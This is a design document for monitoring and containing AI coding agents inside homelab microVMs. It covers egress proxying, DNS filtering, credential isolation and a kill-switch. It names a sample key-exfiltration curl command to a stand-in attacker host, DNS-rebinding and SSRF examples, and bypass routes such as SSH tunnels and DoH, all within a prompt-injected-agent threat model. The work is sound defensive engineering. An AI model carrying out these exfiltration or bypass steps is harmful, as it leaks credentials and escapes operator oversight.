# Research: Network Monitoring, Egress Inspection, and Automated Kill-Switch for Ephemeral Agent MicroVMs

**Status:** Implemented (Phase 1 + Phase 2 across multi-orb architecture; see [ADR-0005](../adr/0005-ephemeral-microvm-agent-workers.md) and [ADR-0006](../adr/0006-persistent-agent-orbs.md))
**Target System:** `homelab` (`agentDispatcher` / `agent-worker` in [`flake.nix`](../../flake.nix), [`modules/services/agent-dispatcher.nix`](../../modules/services/agent-dispatcher.nix), [`modules/microvms/agent-worker.nix`](../../modules/microvms/agent-worker.nix))
**Baseline Architecture:** [ADR-0005: Ephemeral MicroVM Agent Workers (`agentDispatcher`)](../adr/0005-ephemeral-microvm-agent-workers.md)
**Pinned Platform Snapshot:** `nixpkgs` branch `nixos-26.05` (rev `ac588ef1c914865dad517b337ea0eb9694a4021c`), `microvm.nix` (rev `194a254693f49af939a2b53d04982bd4b276fdb3`), per [`flake.lock`](../../flake.lock).

---

## Executive Summary

The current `agentDispatcher` sandbox enforces strong **L3/L4 isolation** against LAN, Tailscale (`100.64.0.0/10`), IPv6, and host services via [`isolation.nft`](../../modules/services/agent-dispatcher/isolation.nft), while keeping state in RAM (`/run/agent-dispatcher` on the host, `tmpfs` in the guest). However, once a packet targets a public IPv4 address on TCP `22, 80, 443` or UDP/TCP `53` (`1.1.1.1`, `9.9.9.9`) or UDP `123`, the host currently has **zero L7/DNS visibility**, **no domain allowlist**, **no egress byte/rate enforcement**, **real credentials inside guest RAM** (`/run/agent-job/github_token` and `/run/agent-job/llm_api_key`), and **no automated kill-switch** short of the 30-minute `RuntimeMaxSec` wall-clock timeout ([`agent-dispatch-once.sh`](../../modules/services/agent-dispatcher/agent-dispatch-once.sh)).

This report evaluates MITM proxies and complementary host-side mechanisms against primary sources and this repository's pinned `nixpkgs` (`nixos-26.05`), and recommends a **two-stage core architecture** (with an optional third stage for packet IDS/eBPF):

1. **Phase 1 (Immediate, zero TLS breakage, highest security/effort ratio):**
   - Drop TCP `22` from `isolation.nft` (the runner clones via HTTPS).
   - Replace direct `1.1.1.1`/`9.9.9.9` forwarding with a **dedicated host-side DNS proxy** (`dnsmasq` v2.93, compiled with `-DHAVE_NFTSET` in pinned `nixpkgs`, or `unbound` v1.26.2) bound exclusively to `br-agent` (`10.240.0.1:53`)—kept completely separate from `homelab`'s existing `services.dnsmasq` on `tailscale0` ([`hosts/homelab/configuration.nix`](../../hosts/homelab/configuration.nix#L251-L264)) so `*.homelab.lan` split-DNS never leaks to the VM.
   - Enable `net.netfilter.nf_conntrack_acct = 1`, `nftables` `quota` / `limit` / `NFLOG` (`ulogd` v2.0.9), and `dnsmasq --nftset` dynamic allowlist enforcement.
   - Implement a **host-side kill-switch controller** that atomically severs networking (`nft` drop set + `conntrack -D -s 10.240.0.2` + `ip link set tap-agent0 down`), revokes the GitHub installation token (`DELETE https://api.github.com/installation/token`), terminates the transient unit (`systemctl kill --signal=SIGKILL agent-vm-issue-<N>.service`), preserves sanitized incident forensics outside `current-job`, and labels the issue `agent-killed-policy`.
2. **Phase 2 (Full L7 inspection + "Secretless Guest"):**
   - Introduce `mitmdump` (`pkgs.mitmproxy` v12.2.3) with a Python policy addon (`tls_clienthello`, `tls_failed_client`, `requestheaders`, `request`, `tcp_message`, `flow.kill()`) isolated under a dedicated `agent-proxy` UID (with `nftables` `meta skuid` `output` SSRF drops and optional `NetworkNamespacePath=`), plus explicit DNS-rebinding-safe dial validation.
   - Propagate the proxy CA via NixOS `security.pki.certificateFiles` and per-runtime env vars (`NODE_EXTRA_CA_CERTS`, `SSL_CERT_FILE`, `NIX_SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE`, `GIT_SSL_CAINFO`, `CARGO_HTTP_CAINFO`) in [`agent-worker.nix`](../../modules/microvms/agent-worker.nix).
   - Move real `github_token` and `llm_api_key` **out of the guest** ("Secretless Guest"): hand the guest synthetic placeholders and have the host proxy swap in real credentials *only* for exact pinned upstream host/path pairs.
3. **Phase 3 (Optional deep packet/kernel telemetry):**
   - Layer `Suricata` v8.0.3 (`services.suricata` in `af-packet` mode on `br-agent` for JA4/EVE correlation) or `tc` `cls_bpf` eBPF hooks on `tap-agent0` only if non-HTTP protocol telemetry or hardware-speed rate policing becomes necessary.

---

## 1. Current Sandbox Baseline & Identified Telemetry/Security Gaps

Direct inspection of the repository shows the exact boundaries today:

| Layer | Current Implementation | Exact Reference | Security / Observability Gap |
| :--- | :--- | :--- | :--- |
| **Guest Hypervisor** | `cloud-hypervisor` via `microvm.nix`, `virtiofs` `ro-store` + optional `agent-job` share, `tmpfs` `/nix/.rw-store`, `/tmp`, `/var/tmp` | [`agent-worker.nix`](../../modules/microvms/agent-worker.nix#L98-L142), [`agent-vm-launcher.nix`](../../pkgs/agent-vm-launcher.nix#L17-L68) | `microvm.nix` defaults `microvm.socket` to `"${hostName}.sock"` (creating `/run/agent-dispatcher/vm/agent-worker.sock` via `--api-socket`), which is currently unused for kill/metrics. |
| **Guest Network & DNS** | `systemd-networkd` static `10.240.0.2/24`, gateway `10.240.0.1`, DNS `["1.1.1.1" "9.9.9.9"]`; `networking.firewall.enable = false` | [`agent-worker.nix`](../../modules/microvms/agent-worker.nix#L145-L154) | Guest talks directly to external resolvers (`1.1.1.1`/`9.9.9.9`); no host-side query log or domain filter. |
| **Host Bridge & Firewall** | `br-agent` (`10.240.0.1/24`) + `tap-agent0` (`agent-vm` user); `inet agent-isolation` drops `input` from `br-agent`, drops IPv6 & `@blocked_v4`, accepts DNS `53` to `1.1.1.1`/`9.9.9.9`, TCP `{ 22, 80, 443 }`, UDP `123`, then masquerades | [`agent-dispatcher.nix`](../../modules/services/agent-dispatcher.nix#L188-L215), [`isolation.nft`](../../modules/services/agent-dispatcher/isolation.nft#L11-L46) | TCP `22` is permitted even though [`agent-job-runner.sh`](../../modules/microvms/agent-job-runner.sh#L53) clones via `https://github.com/$repo.git`. Any public IP on `80/443/22` is reachable with unlimited volume. |
| **Credentials** | Host mints 1-hour single-repo GitHub App token and writes it + `llm_api_key` into `/run/agent-dispatcher/current-job/` (`0400`, `agent-vm`), mounted via `virtiofs` at `/run/agent-job` | [`mint-github-app-token.sh`](../../modules/services/agent-dispatcher/mint-github-app-token.sh#L24-L35), [`agent-dispatch-once.sh`](../../modules/services/agent-dispatcher/agent-dispatch-once.sh#L107-L112) | Prompt-injected agent code running inside the VM can read `GH_TOKEN` and `$ANTHROPIC_API_KEY` from env/files and exfiltrate them to any public `443` endpoint. |
| **Lifecycle & Cleanup** | `systemd-run --unit="agent-vm-$unit" --collect --quiet --wait` with `RuntimeMaxSec`, `MemoryMax`, `CPUQuota`; `EXIT` trap runs `wipe_job_dir` (`rm -rf current-job vm`) | [`agent-dispatch-once.sh`](../../modules/services/agent-dispatcher/agent-dispatch-once.sh#L57-L79) | Only wall-clock timeout can abort a rogue VM; `wipe_job_dir` deletes `JOB_DIR` and `STATE_DIR` on exit, leaving no dedicated incident report if a run is killed mid-flight. |
| **Standalone Sandbox** | `nix run .#agent-vm-sandbox` boots `agent-worker.nix` with `jobDir = null` and `network.enable = false` | [`flake.nix`](../../flake.nix#L84-L91), [`agent-worker.nix`](../../modules/microvms/agent-worker.nix#L42-L83) | Must remain self-contained and bootable offline/airgapped without host `agent-dispatcher` services. |
| **Host Monitoring** | `homelab` already runs Grafana, Prometheus (`127.0.0.1:9090`), Loki (`127.0.0.1:3100`), and Grafana Alloy (`loki.source.journal`) | [`hosts/homelab/configuration.nix`](../../hosts/homelab/configuration.nix#L209-L226), [`modules/services/grafana.nix`](../../modules/services/grafana.nix#L170-L359) | `agent-dispatcher` and `agent-vm-*` journal logs already flow into Loki, but there are no structured proxy/DNS/egress metrics or alerts. |

---

## 2. Architecture Comparison for Tracking & Inspection

### 2.1 MITM TLS-Intercepting Proxy (`mitmproxy` vs Alternatives)

#### 2.1.1 `mitmproxy` / `mitmdump` (`pkgs.mitmproxy` v12.2.3 in pinned `nixpkgs`)

`mitmdump` is the headless CLI companion to `mitmproxy` and supports programmatic inspection and termination via Python addons ([mitmproxy Modes Docs](https://docs.mitmproxy.org/stable/concepts/modes/), [mitmproxy Addons Overview](https://docs.mitmproxy.org/stable/addons/overview/)). Note that `nixpkgs` (`nixos-26.05`) packages `mitmproxy` v12.2.3 (`pkgs/development/python-modules/mitmproxy/default.nix`) without a built-in `services.mitmproxy` NixOS module, so it is declared directly as a `systemd.services.<name>` unit.

**Explicit Proxy (`--mode regular`) vs Transparent (`--mode transparent`) on `br-agent`:**

| Dimension | Explicit Forward Proxy (`--mode regular`) | Transparent Proxy (`--mode transparent --showhost`) |
| :--- | :--- | :--- |
| **Guest Configuration** | Requires `HTTP_PROXY` / `HTTPS_PROXY` / `http_proxy` / `https_proxy` (e.g., NixOS `networking.proxy.default = "http://10.240.0.1:8080"` plus systemd env propagation). | Zero proxy-env config required in guest; `nftables` redirects TCP `80, 443` entering `br-agent` to host proxy port. |
| **Linux Redirection Mechanism** | Direct TCP connection from `10.240.0.2` to `10.240.0.1:8080`. | Requires `nftables` `nat` `prerouting` `redirect to :8080` (or `dnat to 10.240.0.1:8080`) **and** `input` acceptance on `br-agent` for `:8080`. |
| **Why `redirect` vs `tproxy`?** | N/A | **Critical implementation detail:** In mitmproxy's Linux platform backend ([`mitmproxy/platform/linux.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/platform/linux.py)), `original_addr()` calls `getsockopt(socket.SOL_IP, SO_ORIGINAL_DST, 16)` (const `80`). `SO_ORIGINAL_DST` reads Netfilter conntrack's NAT table, which works with `nftables` `nat` `redirect`/`dnat` ([nftables NAT / redirect](https://wiki.nftables.org/wiki-nftables/index.php/Performing_Network_Address_Translation_(NAT)), [mitmproxy Transparent Howto](https://docs.mitmproxy.org/stable/howto/transparent/)). `nftables` `tproxy` does *not* rewrite NAT conntrack entries, so `SO_ORIGINAL_DST` does not apply without `IP_TRANSPARENT` socket support. |
| **Proxy-Oblivious Binaries** | A compromised or hardcoded tool (e.g., raw Go/Rust/Python socket or `curl --noproxy '*'`) ignores `HTTP_PROXY` and bypasses the proxy unless non-proxy `80/443` forwarding is dropped in `isolation.nft`. | Even proxy-oblivious tools on TCP `80/443` are transparently intercepted before leaving `br-agent`. (Direct non-80/443 TCP is still dropped by `isolation.nft`). |
| **Protocol Clarity (`CONNECT` vs SNI)** | Client sends explicit `CONNECT hostname:443 HTTP/1.1`, triggering `HttpConnectHook` before TLS; works cleanly even if TLS is non-standard or uses IP literals. | Proxy recovers destination IP:port via `SO_ORIGINAL_DST` and extracts hostname from TLS ClientHello SNI or HTTP `Host` header. |
| **Local / WireGuard Modes** | Mitmproxy's `--mode local` uses eBPF to capture processes on the *same* host kernel ([mitmproxy Modes Docs](https://docs.mitmproxy.org/stable/concepts/modes/)); it does not inspect inside a KVM guest unless targeting `cloud-hypervisor` (which emits L2 frames on `tap-agent0`, not host `connect()` syscalls). `--mode wireguard` adds unnecessary crypto/tunnel overhead inside the guest when `br-agent` already provides an L2 link. | Same. |

**Recommended Topology:** Combine **both** defenses: configure `networking.proxy` inside the guest (so proxy-aware tools like `git`, `gh`, `curl`, `nix-daemon`, `claude-code`, `npm`, `cargo`, `pip` use explicit `HTTP_PROXY`/`HTTPS_PROXY` cleanly via `CONNECT`) **and** either drop direct `80/443` forwarding in `isolation.nft` (strict explicit-only, forcing every tool through the proxy or failing fast) or transparently `redirect` stray TCP `80/443` packets on `br-agent` into a second `--mode transparent` listener (or run two `--mode` specs in one `mitmdump` instance, e.g., `--mode regular@10.240.0.1:8080 --mode transparent@10.240.0.1:8081`). Strict explicit-only + dropping direct `80/443` forwarding in `isolation.nft` is simpler and eliminates `SO_ORIGINAL_DST` edge cases while still guaranteeing zero bypass at L3/L4.

**Key Python Addon Hooks & Streaming Semantics** (verified in [`mitmproxy/hooks.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/hooks.py), [`mitmproxy/proxy/layers/http/_hooks.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/proxy/layers/http/_hooks.py), [`mitmproxy/proxy/layers/tls.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/proxy/layers/tls.py), [`mitmproxy/flow.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/flow.py), [`mitmproxy/tcp.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/tcp.py)):

- `running()`: Fires once all addons are loaded and options are configured—use to start background health/metrics tasks or verify policy files.
- `http_connect(flow: http.HTTPFlow)`: Fires in `--mode regular` on `CONNECT host:port`. Setting a non-2xx `flow.response` returns that error to the client and aborts the tunnel *before* TLS interception or upstream dialing. Note: set `--set connection_strategy=eager` if you want upstream DNS/TCP validation during `CONNECT` rather than `lazy` (which defers upstream connect until data arrives, per `HttpConnectedHook` docstring in `_hooks.py`).
- `tls_clienthello(data: tls.ClientHelloData)`: Fires after parsing the client's `ClientHello` before the TLS handshake finishes. Exposes `data.client_hello.sni` and `data.ignore_connection = True` (to pass TLS through un-decrypted if desired—though for untrusted agents, passthrough should *not* be allowed for arbitrary domains).
- `tls_failed_client(data: tls.TlsData)`: Fires when the TLS handshake between mitmproxy and the guest fails—an immediate high-signal indicator of **TLS certificate pinning** or a client rejecting the proxy CA.
- `requestheaders(flow: http.HTTPFlow)`: Fires immediately when request headers are parsed (body is still empty). Ideal for host/path allowlist checks, credential-injection gating, and setting `flow.request.stream = True` selectively for safe large downloads/uploads (or killing disallowed requests before reading the body).
- `request(flow: http.HTTPFlow)`: Fires when the full request body is read. **Critical streaming caveat** from [`_hooks.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/proxy/layers/http/_hooks.py): *"If request streaming is active, this event fires after the entire body has been streamed."* Therefore:
  - Set `body_size_limit` (e.g., `--set body_size_limit=64m`) to bound memory against OOM DoS from a malicious guest.
  - Only enable `stream_large_bodies` (or per-flow `flow.request.stream`) **for response bodies** (e.g., `cache.nixos.org` NAR downloads in `responseheaders`)—keep request-body buffering enabled up to an upload cap so `request()` inspects outbound `POST`/`PUT` bodies **before** forwarding bytes upstream!
- `responseheaders` / `response`: Inspect response status/headers/SSE stream (`Content-Type: text/event-stream` for LLM responses—set `flow.response.stream = True` in `responseheaders` for `api.anthropic.com` so token streaming is never buffered!).
- `tcp_message(flow: tcp.TCPFlow)`: Fires if raw TCP fallback (`tcp_hosts`) is active; chunks TCP streams into `flow.messages[-1]`. Unless explicitly needed, raw TCP mode should be disabled/blocked so non-HTTP protocols on `443` cannot tunnel past HTTP inspection.
- `flow.kill()`: Immediately aborts the flow and tears down the connection ([`mitmproxy/flow.py`](https://github.com/mitmproxy/mitmproxy/blob/main/mitmproxy/flow.py)).

#### 2.1.2 Alternative / Complementary Proxies Compared

| Proxy | Pinned `nixpkgs` (`nixos-26.05`) | NixOS Module | TLS Decryption | L7 Content & Secret Inspection | SSRF / Host-Bypass Defense | Verdict for `agentDispatcher` |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **`mitmproxy` (`mitmdump`)** | Yes (`v12.2.3`) | No (trivial `systemd.services` unit) | Native dynamic CA cert minting | Native Python addons (`requestheaders`, `request`, `tls_clienthello`, `flow.kill()`) | Requires custom dialer/UID `nftables` `output` rules / netns | **Best fit for Phase 2** (rapid Python policy, secretless token swap, SSE streaming, immediate kill-switch hook). |
| **Squid** | Yes (`v7.6`, built with `--with-openssl --enable-ssl-crtd`) | Yes (`services.squid`) | `ssl_bump` (`peek`, `stare`, `splice`, `bump`, `terminate` at `SslBump1`/`2`/`3` — [Squid SslPeekAndSplice](https://wiki.squid-cache.org/Features/SslPeekAndSplice)) | Requires external ICAP/eCAP daemon for header/body secret scanning & rewriting | Built-in `dst` / `to_localhost` ACLs, though DNS rebinding requires careful ACL ordering | Heavier operational footprint; ICAP/eCAP adds C++/daemon complexity vs a single Python addon. |
| **Envoy** | Yes (`v1.36.10`) | Yes (`services.envoy`) | No built-in dynamic MITM forward-proxy cert generator | `dynamic_forward_proxy` + `ext_authz` + `http2_protocol_options.allow_connect` ([Envoy DFP Docs](https://www.envoyproxy.io/docs/envoy/latest/configuration/http/http_filters/dynamic_forward_proxy_filter)) | `ext_authz` runs before DFP DNS lookup; `dns_cache_config` | Excellent if you only want `CONNECT` domain gating + Prometheus metrics without TLS decryption, or as a front proxy, but cannot inspect HTTPS payloads/secrets without custom MITM plumbing. |
| **Stripe `smokescreen`** | **No** (not in pinned `nixpkgs`) | No | None (pure HTTP `CONNECT` tunnel) | Domain/IP ACLs & per-client mTLS identity only ([`stripe/smokescreen` README](https://github.com/stripe/smokescreen/blob/master/README.md)) | **Gold-standard reference** for SSRF/DNS-rebinding mitigation: resolves DNS first and rejects non-publicly-routable IPs before dialing | Great design pattern to replicate in Python/nftables (pre-dial IP validation), but not packaged in `nixpkgs` and does not decrypt TLS or inject secrets. |

#### 2.1.3 CA Certificate Trust Propagation Inside the NixOS Guest

In NixOS, [`nixos/modules/security/ca.nix`](https://github.com/NixOS/nixpkgs/blob/nixos-26.05/nixos/modules/security/ca.nix) concatenates `security.pki.certificateFiles` (or `security.pki.certificates`) with `pkgs.cacert` and installs the bundle at:
- `/etc/ssl/certs/ca-certificates.crt` (canonical NixOS/Debian/Ubuntu path)
- `/etc/ssl/certs/ca-bundle.crt` (legacy NixOS path)
- `/etc/pki/tls/certs/ca-bundle.crt` (RHEL/Fedora compatibility path)
- `/etc/ssl/trust-source` (P11-Kit trust source)

If any non-OpenSSL runtime rejects OpenSSL `BEGIN TRUSTED CERTIFICATE` metadata, NixOS also provides `security.pki.useCompatibleBundle = true` to emit standard `BEGIN CERTIFICATE` entries only ([`ca.nix`](https://github.com/NixOS/nixpkgs/blob/nixos-26.05/nixos/modules/security/ca.nix)).

Because `agent-worker.nix` runs diverse language runtimes (Node.js for `claude-code`, Go for `gh`, C/OpenSSL for `git`/`curl`/`nix`, Python for `aider` and builds, Rust for `cargo`), OS trust store alone is **not** sufficient for every tool. Primary-source trust behavior:

| Runtime / Tool | Reads `/etc/ssl/certs/ca-certificates.crt` automatically? | Required / Precedence Env Var(s) | Primary Source |
| :--- | :--- | :--- | :--- |
| **Nix / `nix-daemon`** | Yes (first default checked) | `NIX_SSL_CERT_FILE` > `SSL_CERT_FILE`; `nixos/modules/services/system/nix-daemon.nix` automatically sets `CURL_CA_BUNDLE = config.security.pki.caBundle` and inherits `networking.proxy.envVars` | [Nix `nix.conf` Reference](https://nix.dev/manual/nix/latest/command-ref/conf-file.html) |
| **Node.js / `claude-code`** | **No** by default on older Node (uses bundled Mozilla roots unless `--use-system-ca` / `NODE_USE_SYSTEM_CA=1` on Node >= 22.15). Claude Code defaults `CLAUDE_CODE_CERT_STORE` to `bundled,system`. | `NODE_EXTRA_CA_CERTS=/etc/ssl/certs/ca-certificates.crt` (must be set before process start); optional `CLAUDE_CODE_GZIP_REQUEST_BODIES=0` if gzip request bodies cause issues | [Node.js CLI Docs (`NODE_EXTRA_CA_CERTS`, `--use-system-ca`)](https://nodejs.org/api/cli.html), [Claude Code Network Configuration](https://code.claude.com/docs/en/network-config) |
| **`curl` / OpenSSL** | Yes (via NixOS OpenSSL/curl defaults) | `CURL_CA_BUNDLE`, `SSL_CERT_FILE`, `SSL_CERT_DIR` | [curl Manpage](https://curl.se/docs/manpage.html) |
| **`git`** | Yes (via libcurl/OpenSSL) | `GIT_SSL_CAINFO`, `http.sslCAInfo` | [git-config Docs](https://git-scm.com/docs/git-config) |
| **Python (`requests` / `pip`)** | **No** (`requests` defaults to `certifi` unless overridden) | `REQUESTS_CA_BUNDLE` > `CURL_CA_BUNDLE`; `PIP_CERT` for `pip` | [Requests SSL Cert Verification](https://requests.readthedocs.io/en/latest/user/advanced/#ssl-cert-verification), [pip HTTPS Certificates](https://pip.pypa.io/en/stable/topics/https-certificates/) |
| **Go (`crypto/x509`, `gh`)** | Yes on Linux (`SystemCertPool` reads standard Unix bundle paths) | `SSL_CERT_FILE`, `SSL_CERT_DIR` | [Go `crypto/x509` Source/Docs](https://pkg.go.dev/crypto/x509) |
| **Rust (`rustls` / `native-tls` / `cargo`)** | `native-tls` uses OpenSSL on Linux; pure `rustls` with `rustls-native-certs` checks `SSL_CERT_FILE` first; `webpki-roots` ignores OS roots | `SSL_CERT_FILE`, `CARGO_HTTP_CAINFO` / `CARGO_HTTP_PROXY_CAINFO` | [`rustls-native-certs`](https://github.com/rustls/rustls-native-certs), [Cargo Config Reference](https://doc.rust-lang.org/cargo/reference/config.html) |
| **`npm`** | Follows Node.js / `cafile` | `NODE_EXTRA_CA_CERTS`, `npm_config_cafile` | [npm Config Docs](https://docs.npmjs.com/cli/v10/using-npm/config) |

**Practical NixOS Guest Rule:** Notice that [`agent-worker.nix`](../../modules/microvms/agent-worker.nix#L216) currently sets `SSL_CERT_FILE` only on `systemd.services.agent-job-runner.environment` (not globally for interactive `agent-vm-shell` or `nix develop` subshells). In Phase 2, adding the proxy CA public cert (`mitmproxy-ca-cert.pem`—**never** `mitmproxy-ca.pem`, which contains the private key! — [mitmproxy Certificates Docs](https://docs.mitmproxy.org/stable/concepts/certificates/)) via `security.pki.certificateFiles` (or passing it via `/run/agent-job` at runtime if per-host/ephemeral CA is desired, noting `security.pki.certificateFiles` bakes the *public* CA cert into `/nix/store` whereas runtime CA avoids store rebuilds) AND setting `environment.variables` for `SSL_CERT_FILE`, `NIX_SSL_CERT_FILE`, `NODE_EXTRA_CA_CERTS`, `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE`, `GIT_SSL_CAINFO`, `PIP_CERT`, `CARGO_HTTP_CAINFO`, and `npm_config_cafile` ensures uniform trust across both `agent-job-runner` and interactive `agent-vm-shell`.

#### 2.1.4 Blind Spots & Bypasses of MITM Proxying

1. **TLS Certificate / Public-Key Pinning:** Any binary pinning a leaf/intermediate key (e.g., `curl --pinnedpubkey`, custom Go `VerifyPeerCertificate`, Rust `webpki-roots` without `rustls-native-certs`, or pinned Node modules) will abort the TLS handshake against the MITM proxy. In `mitmdump`, this triggers `tls_failed_client`—which must be logged and optionally treated as a policy alert rather than silently bypassing inspection.
2. **Non-HTTP Protocols over TCP `443` / `80`:** A compromised agent can open a raw TCP or custom-TLS reverse shell on port `443` to bypass HTTP parsers. Mitmproxy must **disable** `tcp_hosts` / raw TCP passthrough and reject/kill any connection that fails HTTP/TLS parsing (`tls_failed_client` or HTTP parse errors).
3. **SSH on TCP `22`:** [`isolation.nft`](../../modules/services/agent-dispatcher/isolation.nft#L38) currently allows `tcp dport { 22, 80, 443 }`, even though [`agent-job-runner.sh`](../../modules/microvms/agent-job-runner.sh#L53) clones via `https://github.com/$repo.git` with an HTTPS credential helper. Leaving port `22` open creates an unmonitored encrypted egress channel (`ssh -D`, `scp`, `git+ssh` exfiltration). **Drop port `22` immediately.**
4. **QUIC (UDP `443`, [RFC 9000](https://www.rfc-editor.org/rfc/rfc9000)) & DoT (TCP `853`, [RFC 7858](https://www.rfc-editor.org/rfc/rfc7858)):** Already blocked by [`isolation.nft`](../../modules/services/agent-dispatcher/isolation.nft#L40) (`counter drop comment "VM -> anything else"`). Keep them blocked so HTTP/3 and encrypted DNS cannot evade inspection.
5. **DNS-over-HTTPS (DoH, [RFC 8484](https://www.rfc-editor.org/rfc/rfc8484)):** Uses standard TCP `443` (`application/dns-message` to `dns.google`, `cloudflare-dns.com`, `1.1.1.1`, `9.9.9.9`, etc.). A generic HTTPS proxy without a strict domain allowlist allows DoH tunneling; therefore **domain allowlisting** inside the proxy (blocking DoH resolvers and raw IP URLs) is mandatory.
6. **Direct DNS Tunneling (UDP/TCP `53`):** Currently possible to `1.1.1.1` / `9.9.9.9` via `isolation.nft:37`. Must be closed by forcing all DNS through a logged host-side DNS proxy (Section 2.2.1).

#### 2.1.5 Proxy SSRF / Host-Bypass Mitigation (Critical!)

> [!CAUTION]
> **Host-Network Confused Deputy Risk:** Today, `isolation.nft` relies on `iifname "br-agent"` in the `input` and `forward` hooks to block the VM from reaching `127.0.0.1`, RFC1918 LANs, `100.64.0.0/10` (Tailscale), and host services (`*.homelab.lan`). A host-side proxy originates upstream sockets from the **host's `output` hook**, where `iifname` is unset! Without explicit egress confinement on the proxy process itself, a VM sending `CONNECT 127.0.0.1:3000`, `GET http://100.98.72.36:8123/`, or using a **DNS-rebinding domain** (`evil.example` -> `127.0.0.1` or `192.168.1.1`) could use the proxy to scan or attack `homelab` internals.

Three layered defenses eliminate this confused-deputy vector:

1. **Dedicated Proxy UID + `nftables` `output` Enforcement (Kernel Boundary):**
   Run the proxy as a dedicated unprivileged user (e.g., `agent-proxy`) and add an `output` chain to `table inet agent-isolation` matching `meta skuid "agent-proxy"` ([nftables Meta Expressions](https://wiki.nftables.org/wiki-nftables/index.php/Matching_packet_metainformation#Matching_by_socket_UID.2FGID)):
   - `meta skuid "agent-proxy" meta nfproto ipv6 counter drop` (or allow only loopback if needed, never non-loopback IPv6)
   - `meta skuid "agent-proxy" ip daddr @blocked_v4 counter drop` (reusing the exact `@blocked_v4` set from `isolation.nft`, except if the proxy must talk to a local host DNS resolver, allow only `127.0.0.1:53` or use an external resolver / `NetworkNamespacePath`).
   - Because `inet agent-isolation` runs at `priority filter - 10` (and drops in any nftables hook are final), even if the proxy process has a bug or DNS rebinds to `10.0.0.1`, `127.0.0.1`, `169.254.169.254`, `100.64.0.0/10`, or `192.168.0.0/16`, the kernel drops the SYN packet before it leaves the host stack.
2. **Pre-Dial DNS Resolution & IP Pinning in Proxy (Application Layer, `smokescreen` pattern):**
   Before opening an upstream socket, resolve the target hostname in the proxy addon, reject any result containing private/loopback/link-local/CGNAT/multicast/reserved IPs (`ipaddress.ip_address(ip).is_private` / `.is_loopback` / `.is_link_local` / `100.64.0.0/10`), and **connect directly to the validated IP** (preventing TOCTOU DNS rebinding between validation and `connect()`, as implemented by [`stripe/smokescreen`](https://github.com/stripe/smokescreen/blob/master/README.md)). In mitmproxy, use `--set connection_strategy=eager` and set `flow.server_conn.address = (validated_ip, port)` with `sni = original_host` in `server_connect` / `http_connect`.
3. **Optional Network Namespace Isolation (`systemd.exec` `NetworkNamespacePath=`):**
   Under systemd (`systemd.exec(5)` [`NetworkNamespacePath=`](https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html)), the proxy can run inside a dedicated network namespace connected to `br-agent` on one veth and to the WAN interface (via its own NAT/veth) on the other—making host loopback (`127.0.0.1`) and `tailscale0` completely invisible in its routing table. Combined with `meta skuid`, Option 1 + 2 is already kernel-enforced with minimal wiring; `NetworkNamespacePath=` adds full loopback separation if desired.

#### 2.1.6 Credential-Injection ("Secretless Guest") Synergy

Instead of placing real credentials inside `/run/agent-job/` (which is shared into the guest over `virtiofs`), the host dispatcher can write **synthetic placeholder tokens** to `JOB_DIR` (e.g., `github_token = "<PLACEHOLDER_GH_TOKEN>"`, `llm_api_key = "<PLACEHOLDER_LLM_KEY>"`), while passing the real secrets to the host proxy via systemd `LoadCredential=` (`%d/github_token`, `%d/llm_api_key`) or a `0400` root/proxy-owned file under `/run/agent-dispatcher/proxy-secrets/` (never mounted into the guest!).

- **Header Replacement Rules (Strict Host + Path Pinning):**
  - **Anthropic API key:** Only inject `x-api-key: <REAL_LLM_KEY>` when scheme is `https`, port is `443`, `pretty_host == "api.anthropic.com"`, and request header `x-api-key` equals the guest placeholder. (Note: `claude-code` sends `x-api-key`; other backends using OpenAI-compatible `Authorization: Bearer` can match exact `Authorization` placeholder to their pinned API host).
  - **GitHub Installation Token:** Only inject when scheme is `https`, port is `443`, and `pretty_host` is `api.github.com` (`Authorization: token <REAL>` / `Bearer <REAL>`) or `github.com` (HTTP Basic Auth header generated by `git`'s `credential.helper` for `x-access-token:<PLACEHOLDER>` -> re-encoded with `<REAL_GH_TOKEN>`, **scoped further by path prefix `/OWNER/REPO.git` or `/repos/OWNER/REPO/`**!). Note that GitHub release/archive/LFS downloads redirect to `objects.githubusercontent.com` / `codeload.github.com` with pre-signed query strings and must **not** receive `Authorization` headers (nor does `git` send Basic auth across hosts by default).
- **Exfiltration Canary Benefit:** Even if a prompt-injected coding agent runs `env` and tries `curl -d "$ANTHROPIC_API_KEY" https://evil.example/` or embeds it in a URL, header, or `git` commit/PR body, two protections fire simultaneously:
  1. The agent **only possesses the placeholder**, so the real secret never leaves the host.
  2. The proxy detects the placeholder anywhere outside the pinned upstream auth header and **immediately triggers the kill-switch**.

---

### 2.2 Non-MITM / Complementary Host-Side Telemetry & Enforcement

#### 2.2.1 Host-Side Logging & Filtering DNS Proxy

Replacing direct `1.1.1.1`/`9.9.9.9` access with a dedicated host DNS service on `10.240.0.1:53` provides immediate L7 domain visibility without touching TLS certificates or breaking pinned clients:

| DNS Engine | Pinned `nixpkgs` (`nixos-26.05`) | Query Logging | Dynamic `nftables` Integration | Filtering / Policy | Notes for `homelab` |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **`dnsmasq`** | `v2.93` (built with `-DHAVE_NFTSET` per `pkgs/by-name/dn/dnsmasq/package.nix`) | `--log-queries` / `--log-queries=extra` to syslog/journald or `--log-facility=<path>` ([dnsmasq(8)](https://thekelleys.org.uk/dnsmasq/docs/dnsmasq-man.html)) | **Native `--nftset=/<domain>/4#inet#agent-isolation#allowed_v4`** populates `nft` IP sets on resolution | Static `address=/blocked.tld/` NXDOMAIN/0.0.0.0 or `--nftset` allowlist | **Crucial:** `homelab` already uses `services.dnsmasq` for `tailscale0` with `address = "/homelab.lan/100.98.72.36"` ([`hosts/homelab/configuration.nix`](../../hosts/homelab/configuration.nix#L251-L264)). Run a **separate** `systemd.services.agent-dns` instance with `--interface=br-agent --bind-interfaces --no-hosts --no-resolv` so `homelab.lan` never leaks to the VM. |
